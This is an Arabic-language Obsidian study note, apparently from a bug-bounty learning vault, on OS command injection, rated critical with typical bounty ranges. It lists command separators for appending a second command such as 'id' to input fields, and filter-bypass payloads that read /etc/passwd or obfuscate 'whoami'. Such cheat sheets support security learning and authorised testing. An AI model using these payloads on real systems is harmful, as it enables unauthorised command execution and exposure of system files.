> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[07-server-side-vulnerabilities/README|🖥️ ثغرات جانب الخادم]] / [[07-server-side-vulnerabilities/04-command-injection-and-ssti/README|📁 04-command-injection-and-ssti]]

---

# 🖥️ حقن أوامر نظام التشغيل (OS Command Injection)

> **المرحلة**: 07.4 | **الخطورة**: Critical | **متوسط المكافأة**: $3,000 - $15,000

---

## ⚡ فواصل الأوامر الأساسية (Command Separators)
جرب إلحاق هذه الرموز بالمدخلات (مثل حقل فحص الـ IP/Ping، حقل تحويل ملفات، حقل اسم المستخدم):

- `; id`
- `| id`
- `|| id`
- `& id`
- `&& id`
- `$(id)`
- `` `id` ``

---

## 🛡️ تجاوز فلاتر المسافات (Whitespace Bypasses)
إذا كان السيرفر يمنع المسافات:
- `$IFS$9`: `cat$IFS$9/etc/passwd`
- `{cat,/etc/passwd}`
- `cat</etc/passwd`
- تجميع الكلمات: `w'h'o'a'm'i`
